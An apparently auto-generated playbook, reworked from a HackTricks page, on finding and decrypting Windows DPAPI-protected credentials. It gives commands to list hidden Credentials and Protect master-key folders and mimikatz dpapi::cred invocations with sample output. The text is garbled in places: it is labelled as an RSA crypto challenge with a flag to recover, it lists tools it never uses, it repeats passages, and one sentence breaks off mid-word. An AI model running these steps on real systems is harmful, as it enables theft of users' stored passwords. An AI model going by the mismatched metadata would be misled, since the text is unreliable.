# DPAPI - Extracting Passwords

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-67390E7A3510152D`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/windows-local-privilege-escalation/dpapi-extracting-passwords.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/dpapi-extracting-passwords.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

The Data Protection API (DPAPI) is primarily utilized within the Windows operating system for the symmetric encryption of asymmetric private keys, leveraging either user or system secrets as a significant source of entropy. This approach simplifies encryption for developers by enabling them to encrypt data using a key derived from the user's logon secrets or, for system encryption, the system's domain authentication secrets, thus obviating the need for developers to manage the protection of the encryption key themselves.

## Concept

The Data Protection API (DPAPI) is primarily utilized within the Windows operating system for the symmetric encryption of asymmetric private keys, leveraging either user or system secrets as a significant source of entropy. This approach simplifies encryption for developers by enabling them to encrypt data using a key derived from the user's logon secrets or, for system encryption, the system's domain authentication secrets, thus obviating the need for developers to manage the protection of the encryption key themselves.

## Objective

Reproduce the documented solution for DPAPI - Extracting Passwords and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Credential Files
- Credential Files (command 2)
- Master Keys

## Tools

python, file, smbclient

## Phases

### analysis: Credential Files

The credentials files protected could be located in: Get credentials info using mimikatz dpapi::cred, in the response you can find interesting info such as the encrypted data and the guidMasterKey. You can use mimikatz module dpapi::cred with the appropiate /masterkey to decrypt:

Documented artifact:
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\

**Expected:** mimikatz dpapi::cred /in:C:\Users\\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]

### analysis: Credential Files (command 2)

The credentials files protected could be located in: Get credentials info using mimikatz dpapi::cred, in the response you can find interesting info such as the encrypted data and the guidMasterKey. You can use mimikatz module dpapi::cred with the appropiate /masterkey to decrypt:

Documented artifact:
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:

**Expected:** mimikatz dpapi::cred /in:C:\Users\\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]

### analysis: Master Keys

The DPAPI keys used for encrypting the user's RSA keys are stored under %APPDATA%\Microsoft\Protect\{SID} directory, where {SID} is the Security Identifier of that user. The DPAPI key is stored in the same file as the master key that protects the users private keys. It usually is 64 bytes of random data. (Notice that this directory is protected so you cannot list it usingdir from the cmd, but you can list it from PS). This is what a bunch of Master Keys of a user will looks like: Usually each ma

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/windows-local-privilege-escalation/dpapi-extracting-passwords.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/windows-local-privilege-escalation/dpapi-extracting-passwords.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
